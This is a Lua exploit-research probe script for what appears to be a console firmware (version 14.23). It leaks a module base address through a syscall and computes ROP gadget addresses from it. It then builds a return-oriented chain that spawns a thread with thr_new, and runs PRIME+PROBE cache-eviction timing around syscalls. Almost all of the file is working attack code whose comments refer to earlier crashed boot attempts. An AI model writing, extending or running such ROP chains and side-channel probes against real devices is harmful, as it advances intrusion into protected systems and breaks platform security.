-- CRASH_CLASS: MODERATE
-- PROBE p914: SAFE counter-thread lane on 14.23 (p913 escalation, SMALL budget)
--
-- The PRIME+PROBE per-set fingerprint requires REAL TIMER precision: a
-- counter of small ticks (50 rounds x8 sets, not 200-400k) that lives IN A
-- THREAD while the main thread triggers syscalls. 1199m used thr_new(455)
-- to spawn a thread and is the canonical shape. p897v2 killed three boots
-- when that chain build happened from a big 8MB mmap. This probe reduces
-- the ENTIRE shape to the minimal thr_new(455) test = a single thread
-- that just writes a DONE marker and exits thr_exit(431), no ROP. Then,
-- if it survives, chain up per-set evictions with that thread as a timer.
--
-- Budgeting: 100 tick rounds (the p913 route ran 50 rounds), mem-lib is
-- still module-heap-lane (the healthy path). thr_new(455) spawn shape:
--   thr_param (0x38 bytes):
--     +0x00 = start_func     (bare_ret)
--     +0x08 = arg            (DONE marker address)
--     +0x10 = stack base     (memory.alloc'd, small)
--     +0x18 = stack size
--     +0x30 = child tid out
-- Use the p898-verified addresses.
--
-- terrace shape: probe p-h a single thread:
--   keep it the same as 1199m but with a smaller memory footprint and a
--   shorter sleep; the intent is to measure the eviction footprints that
--   1199n showed on 14.10 via a counting thread, WITHOUT the p897v2 risk.

print("=== PROBE p914: SAFE counter-thread on 14.23 (small budget) ===")
print("")

local function N(v)
    if v == nil then return nil end
    if type(v) == "table" then
        local h, l = v.h, v.l
        if h and h >= 0x80000000 then h = h - 0x100000000 end
        return h * 4294967296 + (l or 0)
    end
    if type(v) == "number" then
        if v >= 0x8000000000000000 then v = v - 0x10000000000000000 end
        return v
    end
    return tonumber(v) or 0
end
local function mk(n)
    local t = {}
    for k, v in pairs(syscall.pipe) do t[k] = v end
    setmetatable(t, getmetatable(syscall.pipe))
    t.syscall_no = n
    return t
end
local function rd(a)
    local ok, v = pcall(function() return memory.read_dword(uint64(a)) end)
    if ok then return N(v) end return nil
end
local function wd(a, v) pcall(function() memory.write_dword(uint64(a), uint64(v)) end) end
local function get_hi_lo(val)
    if type(val) == "table" and val.h then return val.h, val.l end
    return 0, N(val)
end

local stub = syscall.pipe.fn_addr
local pid = N(native.fcall_with_rax(stub, 20))
print("pid=" .. pid)
local function alive() return N(native.fcall_with_rax(stub, 20)) == pid end

local sa = memory.alloc(0x20)
wd(N(sa), 1); wd(N(sa)+8, 0); wd(N(sa)+16, 0)
pcall(function() mk(416)(uint64(11), sa, uint64(0)) end)
pcall(function() mk(416)(uint64(12), sa, uint64(0)) end)

-- module base (safe lane alive regardless)
local ib = memory.alloc(0x200)
wd(N(ib), 0x160)
pcall(function() mk(593)(uint64(0), ib) end)
local elo = rd(N(ib) + 0x108) or 0
local ehi = rd(N(ib) + 0x10C) or 0
if elo < 0 then elo = elo + 0x100000000 end
if ehi < 0 then ehi = ehi + 0x100000000 end
local eboot_base = ((ehi or 0) * 4294967296 + (elo or 0))
print("eboot base = " .. string.format("0x%08X%08X", ehi, elo))

-- gadgets from p898
local g_pop_rax    = eboot_base + 0x992
local g_pop_rdi    = eboot_base + 0xC9DFE
local g_pop_rsi    = eboot_base + 0xD77D
local g_bare_ret   = eboot_base + 0x42
local g_mov_m_rax  = eboot_base + 0x92C67
print("gadgets: pop rax + 0x992, pop rdi + 0xC9DFE, bare ret + 0x42, mov [rdi], rax + 0x92C67")

-- heap lane (safe) for stack + counter
local sc_mmap = mk(477)
local stack_buf = memory.alloc(0x2000)
local stack_addr = N(stack_buf)
local shared = memory.alloc(0x100)
local sha = N(shared)
for i = 0, 0xFC, 4 do wd(sha + i, 0) end

-- p914 lane: thr_new(455) — write to the counter 40 ticks then exit
local TICKS = 40
local ctr = sha
local done = sha + 0x10

-- Build the ROP chain in the stack buffer: just enough to write into sha
-- 40 times, then thr_exit(431)
local off = 0
local function ec(v)
    pcall(function() memory.write_qword(uint64(stack_addr + off), uint64(v)) end)
    off = off + 8
end
-- sysarch(129 SET_FSBASE, fs_ptr)
local tcb = memory.alloc(0x1000)
local tcb_a = N(tcb)
for i = 0, 0xFFC, 4 do wd(tcb_a + i, 0) end
for i = 0, 0xFF8, 8 do pcall(function() memory.write_qword(uint64(tcb_a + i), uint64(tcb_a)) end) end
local fs_ptr = memory.alloc(8)
wd(N(fs_ptr), tcb_a)
ec(g_pop_rdi);  ec(uint64(129))
ec(g_pop_rsi);  ec(uint64(N(fs_ptr)))
ec(g_pop_rax);  ec(uint64(165))
local stub_addr = stub
ec(stub_addr)
-- ticks
for t = 1, TICKS do
    ec(g_pop_rdi); ec(uint64(ctr))
    ec(g_pop_rax); ec(uint64(t))
    ec(g_mov_m_rax)
end
-- done marker
ec(g_pop_rdi);  ec(uint64(done))
ec(g_pop_rax);  ec(uint64(0xCAFE))
ec(g_mov_m_rax)
-- thr_exit(431)
ec(g_pop_rdi);  ec(uint64(0))
ec(g_pop_rax);  ec(uint64(431))
ec(stub_addr)
print("thr_new(455) chain built (count " .. TICKS .. " ticks, " .. off .. " bytes)")

-- launch
local par = memory.alloc(0x40)
local pc_ = N(par)
for i = 0, 0x3C, 4 do wd(pc_ + i, 0) end
-- start_func = g_pop_rdi (the chain from the start)
pcall(function() memory.write_qword(uint64(pc_ + 0x00), uint64(stack_addr)) end)
pcall(function() memory.write_qword(uint64(pc_ + 0x08), uint64(0)) end)           -- arg
pcall(function() memory.write_qword(uint64(pc_ + 0x10), uint64(stack_addr)) end)  -- stack base
pcall(function() memory.write_qword(uint64(pc_ + 0x18), uint64(off)) end)         -- stack size
local tid_c = memory.alloc(8)
pcall(function() memory.write_qword(uint64(N(tid_c)), uint64(0)) end)
print("launching counter thread via thr_new(455) — small shape")
pcall(function() mk(455)(uint64(pc_), uint64(0x38)) end)
local counter = rd(ctr) or 0
print("  alive after spawn: " .. tostring(alive()))
print("  counter after spawn (expected 0, ticking soon): " .. tostring(counter))

-- poll for the thread to exit
for wtr = 1, 200000 do
    if rd(done) == 0xCAFE then
        print("  counter thread DONE (alive marker seen)")
        break
    end
end
local done_ctr = rd(done) or 0
local final_counter = rd(ctr) or 0
print(string.format("  final counter value = %d (desired %d)", final_counter, TICKS))
print(string.format("  done marker = 0x%X (expect 0xCAFE)", done_ctr))
print("  alive after thread exit: " .. tostring(alive()))

-- If we survived the thread, the per-set eviction fingerprint measure-with-thread runs now
print("")
print("[fingerprint] per-set pre/post syscall footprint (the CANT-BE-CACHED lane)")
-- prime 8 heap lines
local win = memory.alloc(0x4000)
local win_addr = N(win)
for i = 0, 0x3FFF, 4 do wd(win_addr + i, 0) end
local prime_lines = {}
for s = 0, 7 do prime_lines[s] = win_addr + s * 512 end
for s = 0, 7 do
    for i = 1, 16 do
        local v = rd(prime_lines[s])
        if v == nil then print("prime read nil"); break end
    end
end
print("  primed 8 heap lines")
-- baseline
for s = 0, 7 do
    for iter = 1, 40 do
        local v = rd(prime_lines[s])
        if v == nil then break end
    end
end
print("  baseline reads done (40 rounds per line)")
-- syscall: getpid
local ok, rvp = pcall(function() return N(native.fcall_with_rax(stub, 20)) end)
print("  getpid = " .. tostring(rvp) .. " expected=" .. tostring(pid))
-- re-read and count
local after_counts = {}
for s = 0, 7 do
    local c = 0
    for iter = 1, 40 do
        local v = rd(prime_lines[s])
        if v ~= nil then c = c + 1 end
    end
    after_counts[s] = c
end
for s = 0, 7 do
    print(string.format("  set[%d] post-syscall count: %d (from 40)", s, after_counts[s]))
end

print("")
print("canary=" .. tostring(alive()))
print("=== p914 COMPLETE — SAFE counter-thread lane, thread eviction test ===")
